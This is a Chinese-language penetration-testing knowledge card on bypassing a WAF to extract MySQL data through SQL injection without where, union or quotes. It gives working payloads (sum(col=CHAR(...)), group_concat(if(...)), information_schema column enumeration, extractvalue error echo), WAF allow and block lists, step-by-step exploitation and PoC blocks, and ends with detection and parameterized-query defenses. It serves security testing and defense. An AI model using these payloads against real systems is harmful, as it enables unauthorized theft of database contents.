---
id: web-generic-sqli-mysql-nowhere-aggregate-sum-groupconcat-waf-bypass
title: WAF 拦 where/union/order by/and/or 且引号不可用：用 sum(col=CHAR(...)) 条件计数、group_concat(if(cond,col,NULL)) 拼多行、extractvalue 报错回显，无 where 完成 MySQL 取数
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-no-where-aggregate-sqli-waf-bypass
tags:
- sqli
- mysql
- waf-bypass
- group-concat
- aggregate
- extractvalue
- char-function
- error-based
- blind
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1547
  verified_at: '2026-12-25T19:01:21+08:00'
  notes: 已对照原文第 13-14 节与截图（图61 concat 回显、WAF 放行/拦截实测表）核对：sum(col=CHAR(...)) 条件计数、group_concat(if(cond,col,NULL)) 拼多行、limit offset、information_schema 列名枚举、extractvalue 报错回显、CHAR(124) 分隔、ExecuteScalar 首行首列限制与 WAF 规则画像均与原文一致。dedup_review：与同篇漏洞入口卡同 sink 但本卡为通用 MySQL 单标量 WAF 绕过取数写法（适用任意注入点），触发条件/PoC/环境不同，边界成立。未在本机复跑。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-nowhere-aggregate-sum-groupconcat-waf-bypass/
draft: false
kb_aliases:
- 无 where 注入取数
- group_concat(if()) 绕过 where
- sum(c=CHAR(...)) 条件计数
- WAF 拦 where 的替代写法
- extractvalue 报错带数据
- CHAR() 拼字符串绕单引号
- limit offset 不带 where
- 单行单列注入取数
---

## 一句话结论

当注入点只能通过 `ExecuteScalar<string>` 取**首行首列**（不能 `union select` 多列多行）、WAF 又拦 `where`、`union select`、`order by`、`and`/`or`、注释符（`#`、`--`、`/* */`）与 `updatexml`，且上下文令引号不能作为 SQL 字符串定界（如注入值落在单引号属性里）时，仍可用「聚合函数 + 条件表达式 + `CHAR()` + 十六进制字面量」完成取数：条件计数 `select sum(col=CHAR(97,100,109,105,110)) from t`（返回 0/1，等于把 where 塞进聚合参数）；多行拼串 `select group_concat(if(cond,col,NULL)) from t`（`group_concat` 跳过 NULL，不匹配行不产生 0/分隔符）；分页 `limit N offset M` / `limit 0,1` 无 where 也能偏移；列名 `select group_concat(if(table_name=0x706678...,column_name,NULL)) from information_schema.columns`；报错带数据 `select extractvalue(1,concat(CHAR(58),version()))`；多列分隔符用 `CHAR(124)`（`|`）代替字符串常量——这些片段在实测中均返回 200，而 `where`/`union select`/`order by`/`and`/`or`/注释/`updatexml` 返回 403。

## 原理

- **`where` 只是过滤行的语法糖**：条件表达式可放进 `select` 列表的聚合参数里。`col=CHAR(...)` 在 MySQL 中是 0/1 布尔值，`sum()` 把匹配行数聚成一个数字（0 表示无匹配，≥1 表示匹配行数）；`count(*)` 直接数行。
- **`group_concat(if(cond, col, NULL))` 代替 WHERE + GROUP_CONCAT**：`if(cond, col, NULL)` 对不匹配的行返回 NULL，`group_concat` 默认忽略 NULL，因此只有匹配行的 `col` 进入结果（不会像 `if(cond,col,0)` 那样留下多余的 0 和逗号）；多行拼成一个长字符串，一次拿回整列/全部列名。第三个参数取 `NULL` 而不是 `0`。
- **不需要 `where` 的偏移**：`limit 1 offset 5` 或 `limit 0,1` / `limit 0,1` 组合可直接取第 N 行；原句 `... where 1=1 limit 1 offset 5` 的语义可改写成 `... limit 1 offset 5`。
- **为什么只用 `CHAR()`**：上下文（如值被写入单引号定界的属性、或 WAF 拦引号）不允许 SQL 字符串字面量；`CHAR(97,100,109,105,110)` 按字节拼出 `admin`、`CHAR(124)` 是 `|`、`CHAR(58)` 是 `:`、`CHAR(123)`/`CHAR(125)` 是 `{`/`}`；`0x706678...` 十六进制字面量可当字符串比较（表名/表前缀），`0x61646d696e`=`admin`。
- **`extractvalue` 报错带数据**：`extractvalue(xml_frag, xpath_expr)` 的第二参数必须是合法 XPath；不合法时 MySQL 报错把表达式原样拼进错误（如 `XPATH syntax error: ':<value>'`）。`concat(CHAR(58), version())` 以 `:` 开头不是合法 XPath，于是版本等结果随错误信息回显——适合只回显报错、没有正常回显位或做一句话验证（比 `select version()` 更少被拦）。
- **WAF 规则画像（原文实测同一台设备、只换 SQL 片段）**：
  - 放行/200：`select 1`、`select version()`、`limit 0,1`、`limit 1 offset 5`、`select if(1=1,1,0)`、`select case when 1=1 then 1 else 0 end`、`select sleep(1)` / `benchmark(...)`、`select extractvalue(1,concat(CHAR(58),version()))`、`select @@datadir` / `@@hostname` / `@@basedir`、`select sum(1=1)` / `count(*)`、`select group_concat(...)`、`select 0x61646d696e`。
  - 拦截/403：`where`、`order by`、`desc`、注释符 `#` / `--`、`/* ... */`、`updatexml(...)`、`union select`、`and`、`or`。
- **`ExecuteScalar<string>` 的两个限制**：只取第一行第一列（多列要 `concat`，多行要 `group_concat`）；返回值要能转成 `string`（`long`/数字能自动转，`byte[]` 列会 `InvalidCastException`，异常若被页面回显则以错误注释带出但拿不到数据）。

## 触发条件

- MySQL 注入点，执行通道只返回单个字符串/首行首列（如 `DatabaseManager.GetString → connection.ExecuteScalar<string>(sqlString)`），不能 `union select` 多列。
- WAF/过滤规则拦 `where`、`union select`、`order by`、`and`/`or`、注释符、`updatexml` 等常见元素，但未拦 `sum`/`group_concat`/`if()`/`case when`/`extractvalue`/`limit`/`@@变量`/`0x` 十六进制/`CHAR()`/`sleep`/`benchmark`。
- 上下文不能直接用引号字符串（属性单引号定界、引号被过滤/转义）→ 字符串只能用 `CHAR()` 或十六进制字面量。
- 能访问 `information_schema`（MySQL 默认权限即可）或已知表名/表前缀（原文用 `pfx_` 前缀）。

## 利用步骤

1. **摸 WAF**：在注入点逐条换成上列片段，按状态码/响应长度区分 200 与 403，得到「放行集/拦截集」。
2. **基础回显**：`select version()`；多列 `select concat(database(),CHAR(124),version(),CHAR(124),current_user())`；系统变量 `select @@datadir`、`@@hostname`、`@@basedir`、`@@secure_file_priv`；`select count(*) from pfx_user`。
3. **枚举列名（无 where）**：把 `where table_name='pfx_user'` 改成 `if` 条件 + 十六进制表名：`select group_concat(if(table_name=0x706678...,column_name,NULL)) from information_schema.columns`。
4. **条件计数**：`select sum(uname=CHAR(97,100,109,105,110)) from pfx_user` → 返回 `1`（表里有 `admin` 行）。一般地 `select sum(c=CHAR(120)) from t` 表示 `c='x'` 的行数；等价的 `group_concat(if(cond,col,NULL))` 可直接把匹配行的列值取回。
5. **无 where 分页**：`select ... from t limit 1 offset 5` / `limit 0,1`。
6. **报错回显**：`select extractvalue(1,concat(CHAR(58),version()))`——错误信息带回查询结果；没有回显位时用这一句做验证。
7. 若 `sum`/`group_concat`/`extractvalue` 也被拦：退回时间盲注（原文实测 `sleep`/`benchmark` 放行）或用 `case when` 重构；如果 union 被拦但表达式子查询可用，也可在 `concat()` 内嵌子查询。
8. 结合注入点字形约束检查：`where` 拦截下不要写 `where`；引号不可用时全部改用 `CHAR(...)`/`0x...`；花括号等字符用 `CHAR(123)`/`CHAR(125)`。

## PoC

```sql
-- WAF 放行片段（200）
select 1
select version()
select if(1=1,1,0)
select case when 1=1 then 1 else 0 end
select sleep(1)
select extractvalue(1,concat(CHAR(58),version()))
select @@datadir
select sum(1=1)
select count(*)
select group_concat(column_name)
select 0x61646d696e

-- WAF 拦截片段（403）
... where ...
... order by ...
... desc
...
select union select ...
... and ... / ... or ...
updatexml(...)
```

```sql
-- 无 where 取数（注入点字段内）
select sum(uname=CHAR(97,100,109,105,110)) from pfx_user
-- 返回 1：表里有一条 uname='admin'

select group_concat(if(table_name=0x706678...,column_name,NULL)) from information_schema.columns
-- 一次拿整张表的列名；0x706678... 为表名的十六进制写法

select concat(database(),CHAR(124),version(),CHAR(124),current_user())
-- 多列：库名|版本|当前用户

select extractvalue(1,concat(CHAR(58),version()))
-- 报错带出版本；返回 200 且错误信息里出现 XPATH syntax error
```

原文实测：`select sum(uname=CHAR(97,100,109,105,110)) from pfx_user` 返回 `1`；`select * from nope_table_xyz` 报错时异常原文会以 HTML 注释/错误形式回显（同类回显点）。本机未复跑。

## 变体与关联

- [[web-generic-sqli-siteserver-stl-search-ajaxdivid-second-parse-sql-injection]]：该手法在 SiteServer CMS 检索接口 `{stl:sqlContent queryString="..." type="x"}` 上的落地——`ExecuteScalar<string>` 只回首行首列、`ToAttributesString` 把 `"` 换 `'` 导致引号不可用，正是本卡所需环境。
- [[web-generic-sqli-blind-filter-bypass-functions]]：`IF()`/`SLEEP()`/`AND`/`OR` 被关键字过滤时用 `CASE WHEN`、`BENCHMARK()`、`GREATEST()`/`LEAST()` 等重建布尔/时间 oracle；本卡补的是「where/union/order by 也被拦 + 只能取单行单列」的取数写法。
- 变体：`avg()`、`max()`、`min()`、`count(if(...))` 也可做条件聚合；`group_concat(if(cond,concat(col1,CHAR(124),col2),NULL))` 组合多列；`limit` 被拦时可用 `group_concat`/`substring` 定位。
- 边界：若 WAF 连 `sum(`、`group_concat(`、`if(`、`extractvalue(`、`@@`、`information_schema`、`sleep`/`benchmark` 都拦，需换等价函数或时间盲注/布尔盲注；`extractvalue` 报错需页面/日志回显 SQL 报错；App 层若把 `'` 转义但注入点在数字上下文则仍可用普通字符串字面量，不必 `CHAR()`。

## 检测与防御

- **WAF**：把 `sum(`、`group_concat(`、`extractvalue(`、`if(`、`case when`、`@@`、`information_schema`、`sleep(`、`benchmark(`、`0x` 长十六进制与 `limit ... offset` 纳入规则与告警；不要只拦 `where`/`union`/`order by`/`and`/`or`/注释符——本卡证明这组词可被完全绕开。对双引号/单引号内出现分号、`CHAR(`、括号嵌套的请求重点看。
- **根治**：全部 SQL 参数化/预编译（MySQL 扩展协议绑定参数），禁止把用户输入拼进 `ExecuteScalar<string>(sqlString)` 这类字符串查询；标识符（表名/列名/选项名）用白名单映射。
- **数据库最小权限**：业务账号只读且仅授权所需表，不给 `FILE`/高权限函数；限制 `information_schema` 访问（可按需）与错误信息回显（统一错误页，不把 MySQL 报错拼进响应/HTML 注释）。
- **日志检测**：SQL 错误日志中出现 `XPATH syntax error`/`extractvalue` 报错、`group_concat`/`sum(` 异常查询；请求响应中 `XPATH syntax error` 回显；同一来源短时间内大量带 `CHAR(`/`@@datadir`/`information_schema` 的 200/403 探测（WAF 日志中 403 后紧跟变体 200 是典型在摸规则）。
